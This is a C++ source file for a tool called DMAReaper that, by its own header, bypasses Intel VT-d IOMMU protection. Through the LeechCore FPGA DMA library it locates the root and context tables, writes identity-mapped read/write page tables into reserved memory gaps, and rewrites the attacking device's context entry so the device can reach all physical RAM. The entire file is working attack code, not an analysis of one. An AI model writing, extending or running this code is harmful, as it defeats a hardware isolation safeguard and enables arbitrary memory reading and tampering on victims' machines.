/**
 * @file DMAReaper.cpp
 * @brief Intel VT-d IOMMU Bypass Implementation
 *
 * This implementation bypasses Intel VT-d protection by:
 * 1. Finding the Root Table in RAM (via MMIO or scanner)
 * 2. Creating identity-mapped page tables
 * 3. Writing new Context Table Entry with full RAM access
 * 4. Updating Root Table Entry to point to new context
 * 5. Invalidating IOMMU caches (when MMIO is accessible)
 */

#include "DMAReaper.h"
#include <cstdio>
#include <cstdarg>
#include <cstring>
#include <stdexcept>
#include <algorithm>

//-----------------------------------------------------------------------------
// Lifecycle Management
//-----------------------------------------------------------------------------

DMAReaper::DMAReaper() {
}

DMAReaper::~DMAReaper() {
    Close();
}

bool DMAReaper::Initialize(const char* device, const char* remote) {
    LC_CONFIG config = { 0 };
    config.dwVersion = LC_CONFIG_VERSION;
    config.dwPrintfVerbosity = m_config.verbose ? LC_CONFIG_PRINTF_V : 0;

    bool isRemoteDevice = (strncmp(device, "rpc://", 6) == 0) ||
                          (strncmp(device, "rawudp://", 9) == 0);

    if (remote && remote[0] != '\0') {
        strncpy_s(config.szRemote, remote, MAX_PATH - 1);
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Connecting to remote: %s (device: %s)\n", remote, device);
    } else if (isRemoteDevice) {
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Connecting to: %s\n", device);
    } else {
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Initializing local device: %s\n", device);
    }

    PLC_CONFIG_ERRORINFO pErrorInfo = nullptr;
    m_hLC = LcCreateEx(&config, &pErrorInfo);

    if (!m_hLC) {
        LogUI("[-] 无法初始化设备\n");
        if (pErrorInfo) {
            if (pErrorInfo->cwszUserText > 0) {
                LogVerbose("[-] Error: %S\n", pErrorInfo->wszUserText);
            }
            LcMemFree(pErrorInfo);
        }
        return false;
    }

    if (pErrorInfo) {
        LcMemFree(pErrorInfo);
    }

    LogUI("[+] 设备连接成功\n");
    LogVerbose("[+] LeechCore device initialized: %s\n", config.szDeviceName);
    return true;
}

void DMAReaper::Close() {
    CloseLogFile();
    if (m_hLC) {
        LcClose(m_hLC);
        m_hLC = nullptr;
    }
}

//-----------------------------------------------------------------------------
// File Logging (for crash debugging)
//-----------------------------------------------------------------------------

bool DMAReaper::OpenLogFile(const char* path) {
    CloseLogFile();
    m_logFile = fopen(path, "a");
    if (!m_logFile) return false;
    fprintf(m_logFile, "\n========== LOG SESSION START ==========\n");
    fflush(m_logFile);
    return true;
}

void DMAReaper::CloseLogFile() {
    if (m_logFile) {
        fprintf(m_logFile, "========== LOG SESSION END ==========\n\n");
        fflush(m_logFile);
        fclose(m_logFile);
        m_logFile = nullptr;
    }
}

//-----------------------------------------------------------------------------
// Logging
//-----------------------------------------------------------------------------

void DMAReaper::Log(LogLevel level, const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(level, buffer, m_logUserData);
    }
    if (m_logFile) {
        fputs(buffer, m_logFile);
        fflush(m_logFile);
    }
}

void DMAReaper::LogUI(const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(LogLevel::UI, buffer, m_logUserData);
    }
    if (m_logFile) {
        fputs(buffer, m_logFile);
        fflush(m_logFile);
    }
}

void DMAReaper::LogVerbose(const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(LogLevel::Verbose, buffer, m_logUserData);
    }
    if (m_logFile) {
        fputs(buffer, m_logFile);
        fflush(m_logFile);
    }
}

//-----------------------------------------------------------------------------
// Memory Access Helpers
//-----------------------------------------------------------------------------

bool DMAReaper::ReadBytes(uint64_t addr, size_t size, uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;
    return LcRead(m_hLC, addr, (DWORD)size, buffer) != 0;
}

bool DMAReaper::WriteBytes(uint64_t addr, size_t size, const uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;
    return LcWrite(m_hLC, addr, (DWORD)size, (PBYTE)buffer) != 0;
}

uint64_t DMAReaper::ReadU64(uint64_t addr) {
    uint64_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U64");
    }
    return value;
}

uint32_t DMAReaper::ReadU32(uint64_t addr) {
    uint32_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U32");
    }
    return value;
}

bool DMAReaper::WriteU64(uint64_t addr, uint64_t value) {
    return WriteBytes(addr, sizeof(uint64_t), (const uint8_t*)&value);
}

bool DMAReaper::WriteU32(uint64_t addr, uint32_t value) {
    return WriteBytes(addr, sizeof(uint32_t), (const uint8_t*)&value);
}

// SEH-protected DMA read for crash prevention during auto-detect
static bool SafeDmaRead(HANDLE hLC, uint64_t addr, DWORD size, uint8_t* buffer) {
    __try {
        return LcRead(hLC, addr, size, buffer) != 0;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        return false;
    }
}

//-----------------------------------------------------------------------------
// FPGA Device ID Query (zero-crash fast path via USB)
//-----------------------------------------------------------------------------

bool DMAReaper::TryGetFpgaDeviceId(uint16_t* outDeviceId) {
    if (!m_hLC || !outDeviceId) return false;
    QWORD val = 0;
    if (LcGetOption(m_hLC, LC_OPT_FPGA_DEVICE_ID, &val) && val != 0) {
        *outDeviceId = (uint16_t)val;
        return true;
    }
    return false;
}

//-----------------------------------------------------------------------------
// Physical Memory Allocation
//-----------------------------------------------------------------------------

/**
 * @brief Find safe memory in gaps between OS RAM ranges (search from END)
 *
 * The memory map from the OS shows RAM ranges. Gaps between these ranges are
 * MMIO regions or reserved memory that the OS will never allocate from.
 * This makes them safe for our page tables.
 *
 * IMPORTANT: We search from the END of each gap because:
 * - MMIO devices typically map at lower addresses in reserved regions
 * - The end of the gap (just before next RAM range) is safer
 *
 * Example memory map:
 *   RAM: 0x00000000 - 0x0009FFFF (640 KB)
 *   GAP: 0x000A0000 - 0x000FFFFF (384 KB) <- Legacy video/BIOS, reserved
 *   RAM: 0x00100000 - 0x34593000 (836 MB)
 *   GAP: 0x35FCA000 - 0x39FFF000 (64 MB)  <- We use END of this gap
 *   GAP: 0x3A000000 - 0x100000000 (3 GB)  <- Large PCI MMIO region
 *   RAM: 0x100000000 - ...
 *
 * @param requiredSize Size needed in bytes (should be page-aligned)
 * @return Physical address in a reserved gap (from END), or 0 if not found
 */
uint64_t DMAReaper::FindMemoryInReservedGaps(uint64_t requiredSize) {
    if (m_config.memoryMap.empty()) {
        LogVerbose("[!] No memory map available, cannot find reserved gaps\n");
        return 0;
    }

    LogVerbose("[*] Searching for safe memory in reserved gaps (from END)...\n");
    LogVerbose("    Memory map has %zu ranges\n", m_config.memoryMap.size());
    LogVerbose("    Required size: 0x%llX (%llu KB)\n", requiredSize, requiredSize / 1024);

    const uint64_t FOUR_GB = 0x100000000ULL;
    const uint64_t ONE_MB = 0x100000ULL;
    const uint64_t MIN_GAP_SIZE = 100ULL * 1024 * 1024;  // 100MB minimum

    // Sort ranges by start address (in case they're not sorted)
    std::vector<MemoryRange> sortedRanges = m_config.memoryMap;
    std::sort(sortedRanges.begin(), sortedRanges.end(),
              [](const MemoryRange& a, const MemoryRange& b) {
                  return a.start < b.start;
              });

    // Print memory map and gaps for debugging
    LogVerbose("    Memory map (sorted) with gaps:\n");
    for (size_t i = 0; i < sortedRanges.size(); i++) {
        // Print gap before this range
        uint64_t gapStart, gapEnd;
        if (i == 0) {
            gapStart = 0;
            gapEnd = sortedRanges[i].start;
        } else {
            gapStart = sortedRanges[i - 1].end;
            gapEnd = sortedRanges[i].start;
        }
        if (gapEnd > gapStart) {
            uint64_t gapSize = gapEnd - gapStart;
            LogVerbose("      GAP: 0x%016llX - 0x%016llX (%.1f MB)%s\n",
                       gapStart, gapEnd, gapSize / (1024.0 * 1024.0),
                       gapSize >= MIN_GAP_SIZE ? " <-- CANDIDATE (>100MB)" : "");
        }
        // Print RAM range
        LogVerbose("      [%zu] 0x%016llX - 0x%016llX (%.1f MB) RAM\n",
                   i, sortedRanges[i].start, sortedRanges[i].end,
                   (sortedRanges[i].end - sortedRanges[i].start) / (1024.0 * 1024.0));
    }

    // Collect all gaps >= 100MB (large reserved regions only)
    struct GapInfo {
        uint64_t start;
        uint64_t end;
        uint64_t size;
    };
    std::vector<GapInfo> candidateGaps;

    for (size_t i = 1; i < sortedRanges.size(); i++) {
        uint64_t gapStart = sortedRanges[i - 1].end;
        uint64_t gapEnd = sortedRanges[i].start;

        if (gapEnd <= gapStart) continue;

        uint64_t gapSize = gapEnd - gapStart;

        // Only consider gaps >= 100MB (large reserved regions, safer)
        if (gapSize >= MIN_GAP_SIZE) {
            candidateGaps.push_back({gapStart, gapEnd, gapSize});
        }
    }

    if (candidateGaps.empty()) {
        LogVerbose("[-] No gaps >= 100MB found\n");
        return 0;
    }

    LogVerbose("[*] Found %zu candidate gaps >= 100MB\n", candidateGaps.size());

    // Strategy 1: Prefer gaps below 4GB, allocate from END
    LogVerbose("[*] Strategy 1: Looking for gaps below 4GB (allocate from END)...\n");

    for (const auto& gap : candidateGaps) {
        // Check if gap is below 4GB
        if (gap.start >= FOUR_GB) continue;

        // Skip if gap starts below 1MB (legacy area)
        uint64_t effectiveStart = (gap.start < ONE_MB) ? ONE_MB : gap.start;
        if (effectiveStart >= gap.end) continue;

        uint64_t effectiveSize = gap.end - effectiveStart;
        if (effectiveSize < requiredSize) continue;

        // Allocate from END of gap (align down to page boundary)
        uint64_t alignedAddr = (gap.end - requiredSize) & ~0xFFFULL;

        // Make sure we don't go below effectiveStart
        if (alignedAddr < effectiveStart) continue;

        LogVerbose("[+] Found gap: 0x%016llX - 0x%016llX (%.1f MB)\n",
                   gap.start, gap.end, gap.size / (1024.0 * 1024.0));
        LogVerbose("[+] Using address from END: 0x%016llX\n", alignedAddr);
        return alignedAddr;
    }

    // Strategy 2: Look for gaps anywhere (above 4GB), allocate from END
    LogVerbose("[*] Strategy 2: Looking for gaps above 4GB (allocate from END)...\n");

    for (const auto& gap : candidateGaps) {
        if (gap.size < requiredSize) continue;

        // Allocate from END of gap
        uint64_t alignedAddr = (gap.end - requiredSize) & ~0xFFFULL;

        if (alignedAddr < gap.start) continue;

        LogVerbose("[+] Found gap: 0x%016llX - 0x%016llX (%.1f MB)\n",
                   gap.start, gap.end, gap.size / (1024.0 * 1024.0));
        LogVerbose("[+] Using address from END: 0x%016llX\n", alignedAddr);
        return alignedAddr;
    }

    LogVerbose("[-] No suitable gap found in memory map\n");
    return 0;
}


//-----------------------------------------------------------------------------
// Intel VT-d Table Operations
//-----------------------------------------------------------------------------

bool DMAReaper::ReadRootTableEntry(uint64_t rootTableBase, uint8_t bus, INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return ReadBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (uint8_t*)&rte);
}

bool DMAReaper::WriteRootTableEntry(uint64_t rootTableBase, uint8_t bus, const INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return WriteBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (const uint8_t*)&rte);
}

bool DMAReaper::ReadContextTableEntry(uint64_t contextTableBase, uint8_t devfn, INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return ReadBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (uint8_t*)&cte);
}

bool DMAReaper::WriteContextTableEntry(uint64_t contextTableBase, uint8_t devfn, const INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return WriteBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (const uint8_t*)&cte);
}

//-----------------------------------------------------------------------------
// Identity-Mapped Page Tables
//-----------------------------------------------------------------------------

/**
 * @brief Build 4-level identity-mapped page tables (PML4 → PDPT → PD)
 *
 * Uses 2MB large pages for efficiency. Maps configurable RAM size (default 64GB).
 *
 * Intel VT-d PTE format:
 * - Bit 0: Read
 * - Bit 1: Write
 * - Bit 7: SuperPage (1 = large page)
 *
 * @return PML4 address (page table root)
 */
uint64_t DMAReaper::BuildIdentityPageTables(uint64_t baseAddr) {
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap <= 0) numGbToMap = 64;
    if (numGbToMap > 512) numGbToMap = 512;

    LogVerbose("[*] Building Intel identity-mapped page tables at 0x%016llX\n", baseAddr);
    LogVerbose("    Target RAM size: %d GB\n", numGbToMap);

    const uint64_t PAGE_SIZE_LOCAL = 0x1000;
    const uint64_t LARGE_PAGE_SIZE = 0x200000;  // 2MB

    const uint64_t PERM_BITS = 0x3;              // R + W
    const uint64_t LARGE_PAGE_BIT = (1ULL << 7);

    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE_LOCAL;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE_LOCAL);

    // PML4 (single entry pointing to PDPT)
    LogVerbose("[*] Writing PML4 table...\n");
    uint8_t pml4[0x1000] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;
    pml4Entries[0] = pdptAddr | PERM_BITS;
    if (!WriteBytes(pml4Addr, 0x1000, pml4)) {
        LogVerbose("[-] Failed to write PML4\n");
        return 0;
    }

    // PDPT (one entry per GB)
    LogVerbose("[*] Writing PDPT table (%d entries)...\n", numGbToMap);
    uint8_t pdpt[0x1000] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;
    for (int i = 0; i < numGbToMap; i++) {
        pdptEntries[i] = (pdBaseAddr + (i * PAGE_SIZE_LOCAL)) | PERM_BITS;
    }
    if (!WriteBytes(pdptAddr, 0x1000, pdpt)) {
        LogVerbose("[-] Failed to write PDPT\n");
        return 0;
    }

    // PD tables (512 × 2MB pages per PD)
    LogVerbose("[*] Writing %d PD tables...\n", numGbToMap);
    for (int pdIndex = 0; pdIndex < numGbToMap; pdIndex++) {
        uint8_t pd[0x1000] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;
        for (int i = 0; i < 512; i++) {
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * LARGE_PAGE_SIZE;
            pdEntries[i] = physAddr | PERM_BITS | LARGE_PAGE_BIT;
        }
        if (!WriteBytes(pdBaseAddr + (pdIndex * PAGE_SIZE_LOCAL), 0x1000, pd)) {
            LogVerbose("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }
    }

    LogVerbose("[+] Intel page tables built: %d GB identity mapping\n", numGbToMap);
    return pml4Addr;
}

//-----------------------------------------------------------------------------
// VT-d Config Validation
//-----------------------------------------------------------------------------

/**
 * @brief Validate VT-d hardware config before building page tables
 *
 * Checks SAGAW, SLLPS, GSTS against what we need:
 * - SAGAW bit 2 (48-bit/4-level) must be supported for AW=2
 * - SLLPS bit 0 (2MB large pages) must be supported
 * - GSTS.TES must be set (translation enabled)
 *
 * @return true if all critical requirements met
 */
bool DMAReaper::ValidateVtdConfig() {
    const auto& hw = m_config.vtdHw;

    if (!hw.loaded) {
        LogVerbose("[!] VT-d hardware config not loaded (vtd_config.json missing?)\n");
        LogVerbose("[!] Proceeding with hardcoded defaults (AW=2, 2MB pages)\n");
        return true;  // Allow fallback to hardcoded values
    }

    LogVerbose("[*] Validating VT-d hardware config...\n");
    LogVerbose("    SAGAW: 0x%X (39-bit:%s, 48-bit:%s, 57-bit:%s)\n",
               hw.sagaw,
               (hw.sagaw & 0x02) ? "yes" : "no",
               (hw.sagaw & 0x04) ? "yes" : "no",
               (hw.sagaw & 0x08) ? "yes" : "no");
    LogVerbose("    MGAW:  %u bits\n", hw.mgaw);
    LogVerbose("    SLLPS: 0x%X (2MB:%s, 1GB:%s)\n",
               hw.sllps,
               (hw.sllps & 0x1) ? "yes" : "no",
               (hw.sllps & 0x2) ? "yes" : "no");
    LogVerbose("    GSTS:  0x%08X (TES:%s, QIES:%s)\n",
               hw.globalStatus,
               (hw.globalStatus & INTEL_VTD_GSTS::TES) ? "yes" : "no",
               (hw.globalStatus & INTEL_VTD_GSTS::QIES) ? "yes" : "no");
    LogVerbose("    RWBF:  %s\n", hw.rwbf ? "required" : "not required");
    LogVerbose("    ECAP.C (page-walk coherency): %s\n", hw.pageWalkCoherency ? "yes" : "no");
    LogVerbose("    Original CTE: TT=%d, AW=%d, DID=%u\n", hw.origTT, hw.origAW, hw.origDID);

    bool valid = true;

    // Check SAGAW supports 48-bit (AW=2 requires SAGAW bit 2)
    if (!(hw.sagaw & 0x04)) {
        LogVerbose("[-] CRITICAL: SAGAW does not support 48-bit (4-level page tables)\n");
        LogVerbose("    Cannot use AW=2. Supported SAGAW: 0x%X\n", hw.sagaw);
        valid = false;
    }

    // Check SLLPS supports 2MB large pages
    if (!(hw.sllps & 0x1)) {
        LogVerbose("[-] CRITICAL: SLLPS does not support 2MB large pages\n");
        LogVerbose("    Cannot build identity mapping with 2MB pages. SLLPS: 0x%X\n", hw.sllps);
        valid = false;
    }

    // Check translation is enabled
    if (!(hw.globalStatus & INTEL_VTD_GSTS::TES)) {
        LogVerbose("[-] CRITICAL: VT-d translation is not enabled (GSTS.TES=0)\n");
        LogVerbose("    IOMMU is not active - no CTE to modify\n");
        valid = false;
    }

    // Check original AW matches a SAGAW-supported value
    uint8_t awBit = 1 << hw.origAW;  // AW=2 -> bit 2
    if (hw.origAW > 0 && !(hw.sagaw & awBit)) {
        LogVerbose("[!] WARNING: Original CTE AW=%d not in SAGAW (0x%X)\n", hw.origAW, hw.sagaw);
    }

    // Informational: QI state
    if (hw.qiEnabled) {
        LogVerbose("[+] QI enabled - will use Queued Invalidation for cache flush\n");
        LogVerbose("    IQ base: 0x%016llX, head: 0x%llX, tail: 0x%llX\n",
                   hw.iqAddr & VTD_ADDR_MASK, hw.iqHead, hw.iqTail);
    } else {
        LogVerbose("[!] WARNING: QI not enabled - cache invalidation may not be possible\n");
    }

    if (valid) {
        LogVerbose("[+] VT-d config validation PASSED\n\n");
    } else {
        LogVerbose("[-] VT-d config validation FAILED\n\n");
    }

    return valid;
}

//-----------------------------------------------------------------------------
// Preemptive Protection (Main Bypass Operation)
//-----------------------------------------------------------------------------

/**
 * @brief Apply identity-mapped page tables to the FPGA device
 *
 * Steps:
 * 1. Read IOMMU capabilities (for invalidation method selection)
 * 2. Locate Root Table (via MMIO or RAM scanner)
 * 3. Read current RTE/CTE (verify RTE exists)
 * 4. Allocate memory for page tables only
 * 5. Validate SAGAW (48-bit support check)
 * 6. Build identity-mapped page tables
 * 7. Modify existing CTE in-place: TT=2(passthrough)->TT=0(second-level), set page table pointer
 * 8. Verify CTE written correctly
 *
 * Note: We modify the existing CTE in the existing Context Table rather than
 * creating a new Context Table + RTE. This preserves other devices' CTEs on the same bus.
 *
 * @return true if CTE verified successfully
 */
bool DMAReaper::PreemptiveProtect(uint64_t rootTableBase, uint16_t deviceId) {
    LogUI("[*] 处理中...\n");
    LogVerbose("\n============================================================\n");
    LogVerbose("  Intel VT-d Preemptive Protection\n");
    LogVerbose("============================================================\n");
    LogVerbose("  Device ID: 0x%04X\n", deviceId);
    LogVerbose("============================================================\n\n");

    uint8_t bus = (deviceId >> 8) & 0xFF;
    uint8_t dev = (deviceId >> 3) & 0x1F;
    uint8_t func = deviceId & 0x07;
    uint8_t devfn = (dev << 3) | func;

    LogVerbose("[*] Target: Bus %02X, Dev %02X, Func %X (devfn=0x%02X)\n\n", bus, dev, func, devfn);

    try {
        // Validate VT-d hardware capabilities before proceeding
        if (m_config.vtdHw.loaded) {
            LogVerbose("[*] Step 0: Validating VT-d hardware configuration...\n");
            if (!ValidateVtdConfig()) {
                LogVerbose("[-] VT-d config validation failed - aborting\n");
                return false;
            }
        } else {
            LogVerbose("[!] No VT-d hardware config loaded - skipping validation\n");
            LogVerbose("[!] Load vtd_config.json for full validation and cache invalidation\n\n");
        }

        LogVerbose("[*] Step 1: Reading Root Table Entry for bus %02X...\n", bus);
        INTEL_ROOT_TABLE_ENTRY currentRte;
        if (!ReadRootTableEntry(rootTableBase, bus, currentRte)) {
            LogVerbose("[-] Failed to read Root Table Entry for bus %02X\n", bus);
            return false;
        }

        bool rtePresent = currentRte.IsPresent();
        uint64_t contextTableBase = currentRte.GetContextTablePtr();

        LogVerbose("[+] Current RTE: lo=0x%016llX, hi=0x%016llX\n", currentRte.lo, currentRte.hi);
        LogVerbose("    Present=%s, ContextTable=0x%016llX\n\n",
              rtePresent ? "YES" : "NO", contextTableBase);

        // Check that RTE exists and has a valid Context Table
        if (!rtePresent || contextTableBase == 0) {
            LogVerbose("[-] RTE not present or Context Table is NULL - cannot modify in-place\n");
            LogVerbose("[-] This device may not be configured by the OS IOMMU driver\n");
            return false;
        }

        // Read current CTE (needed for logging the change from TT=2 to TT=0)
        INTEL_CONTEXT_TABLE_ENTRY currentCte = {0};
        if (ReadContextTableEntry(contextTableBase, devfn, currentCte)) {
            LogVerbose("    Current CTE[%02X]: lo=0x%016llX, hi=0x%016llX\n",
                       devfn, currentCte.lo, currentCte.hi);
            LogVerbose("    Present=%s, Type=%d, PageTable=0x%016llX, AGAW=%d, DomainID=%u\n\n",
                       currentCte.IsPresent() ? "YES" : "NO",
                       currentCte.GetTranslationType(),
                       currentCte.GetPageTablePtr(),
                       currentCte.GetAddressWidth(),
                       currentCte.GetDomainId());
        } else {
            LogVerbose("[-] Failed to read current CTE - will proceed anyway\n\n");
        }

        LogVerbose("[*] Step 2: Finding safe memory for page tables...\n");

        // Calculate required size for page tables:
        // - PML4: 4KB
        // - PDPT: 4KB
        // - PD tables: numGB * 4KB (one PD per GB)
        // Total: ~136KB for 32GB, ~260KB for 64GB
        int numGbToMap = (int)m_config.ramSizeGB;
        if (numGbToMap <= 0) numGbToMap = 64;
        if (numGbToMap > 512) numGbToMap = 512;
        uint64_t requiredSize = (2 + numGbToMap) * 0x1000;  // PML4 + PDPT + PDs

        uint64_t tableMemory = 0;

        // Search for memory in reserved gaps between RAM ranges (MMIO/reserved regions)
        // These regions are safe because OS never allocates from them
        if (!m_config.memoryMap.empty()) {
            LogVerbose("[*] Searching for memory in reserved gaps (>= 100MB)...\n");
            tableMemory = FindMemoryInReservedGaps(requiredSize);
            //tableMemory = FindMemoryInRangeTail(requiredSize);
        }

        if (tableMemory == 0) {
            LogVerbose("[-] Failed to find any suitable memory region\n");
            return false;
        }

        uint64_t pageTableBase = tableMemory;
        LogVerbose("[+] Page table region: 0x%016llX (safe IOMMU territory)\n\n", pageTableBase);

        LogVerbose("[*] Step 6: Building identity-mapped page tables...\n");
        uint64_t pageTableRoot = BuildIdentityPageTables(pageTableBase);
        if (pageTableRoot == 0) {
            LogVerbose("[-] Failed to build identity-mapped page tables\n");
            return false;
        }
        LogVerbose("[+] Page table root (PML4): 0x%016llX\n\n", pageTableRoot);

        LogUI("[*] 正在配置...\n");
        LogVerbose("[*] Step 7: Modifying existing Context Table Entry for devfn=0x%02X...\n", devfn);
        LogVerbose("    Existing Context Table at: 0x%016llX\n", contextTableBase);

        // Build new CTE: change TT from 2 (passthrough) to 0 (second-stage translation)
        // and set the page table pointer to our identity-mapped tables
        //
        // Intel VT-d Legacy Context-Entry Translation Type (T) at bits 3:2:
        //   0 (00b): Second-level translation (uses SLPTPTR) <- We use this
        //   1 (01b): Device-TLB support (reserved if ECAP.DT=0)
        //   2 (10b): Pass-through (reserved if ECAP.PT=0) <- Current state
        //   3 (11b): Reserved
        INTEL_CONTEXT_TABLE_ENTRY newCte;
        newCte.lo = 0x1 |                                    // Present, TT=0 (second-stage) is implicit
                    (pageTableRoot & VTD_ADDR_MASK);         // SLPTPTR (Second-Level Page Table Pointer)

        // Use validated AW and DID from kernel driver config if available,
        // otherwise fall back to hardcoded AW=2 (48-bit), DID=0
        if (m_config.vtdHw.loaded) {
            uint8_t aw = m_config.vtdHw.origAW;
            uint16_t did = m_config.vtdHw.origDID;
            newCte.hi = (aw & 0x7) | ((uint64_t)(did & 0xFFFF) << 8);
            LogVerbose("    Using config: AW=%d, DID=%u (from vtd_config.json)\n", aw, did);
        } else {
            newCte.hi = 0x2;  // AW=2 (48-bit), DID=0
            LogVerbose("    Using hardcoded: AW=2, DID=0 (no vtd_config.json)\n");
        }

        LogVerbose("    Old CTE: lo=0x%016llX, hi=0x%016llX (TT=%d, passthrough)\n",
                   currentCte.lo, currentCte.hi, currentCte.GetTranslationType());
        LogVerbose("    New CTE: lo=0x%016llX, hi=0x%016llX (TT=0, second-stage)\n",
                   newCte.lo, newCte.hi);
        LogVerbose("    Page Table Pointer: 0x%016llX\n", pageTableRoot);

        // Write only this specific CTE, preserving other devices' entries
        if (!WriteContextTableEntry(contextTableBase, devfn, newCte)) {
            LogVerbose("[-] Failed to write Context Table Entry at 0x%016llX + 0x%X\n",
                       contextTableBase, devfn * 16);
            return false;
        }

        LogVerbose("[+] Context Table Entry modified in-place\n");
        LogVerbose("[+] RTE unchanged (still points to: 0x%016llX)\n\n", contextTableBase);

        LogVerbose("[*] Step 9: Verifying Context Table Entry...\n");
        bool verified = false;
        INTEL_CONTEXT_TABLE_ENTRY verifyCte;
        if (ReadContextTableEntry(contextTableBase, devfn, verifyCte)) {
            LogVerbose("    Read-back CTE: lo=0x%016llX, hi=0x%016llX\n",
                       verifyCte.lo, verifyCte.hi);
            LogVerbose("    Present=%d, TT=%d, PTP=0x%016llX, AGAW=%d\n",
                       verifyCte.IsPresent(),
                       verifyCte.GetTranslationType(),
                       verifyCte.GetPageTablePtr(),
                       verifyCte.GetAddressWidth());

            if (verifyCte.IsPresent() &&
                verifyCte.GetTranslationType() == 0x0 &&
                verifyCte.GetPageTablePtr() == pageTableRoot) {
                LogVerbose("[+] Context Table Entry verification PASSED\n");
                LogVerbose("    TT changed from 2 (passthrough) to 0 (second-level)\n");
                LogVerbose("    Page tables at 0x%016llX\n", pageTableRoot);
                verified = true;
            } else {
                LogVerbose("[!] WARNING: Context Table Entry mismatch\n");
                LogVerbose("    Expected: Present=1, TT=0, PTP=0x%016llX\n", pageTableRoot);
                LogVerbose("    Got:      Present=%d, TT=%d, PTP=0x%016llX\n",
                           verifyCte.IsPresent(),
                           verifyCte.GetTranslationType(),
                           verifyCte.GetPageTablePtr());
            }
        } else {
            LogVerbose("[-] Failed to read back Context Table Entry for verification\n");
        }

        LogVerbose("\n============================================================\n");
        LogVerbose("  Intel VT-d Preemptive Protection Complete\n");
        LogVerbose("============================================================\n");
        LogVerbose("  CTE Verified:      %s\n", verified ? "YES" : "NO");
        LogVerbose("============================================================\n\n");

        if (verified) {
            LogUI("[+] 操作成功\n");
        } else {
           LogUI("[-] 操作结束\n");
        }

        return verified;

    } catch (const std::exception& e) {
        LogVerbose("\n[!] FATAL: Unhandled exception in PreemptiveProtect: %s\n", e.what());
        LogVerbose("[!] This likely means IOMMU MMIO registers are not accessible via DMA.\n");
        return false;
    }
}
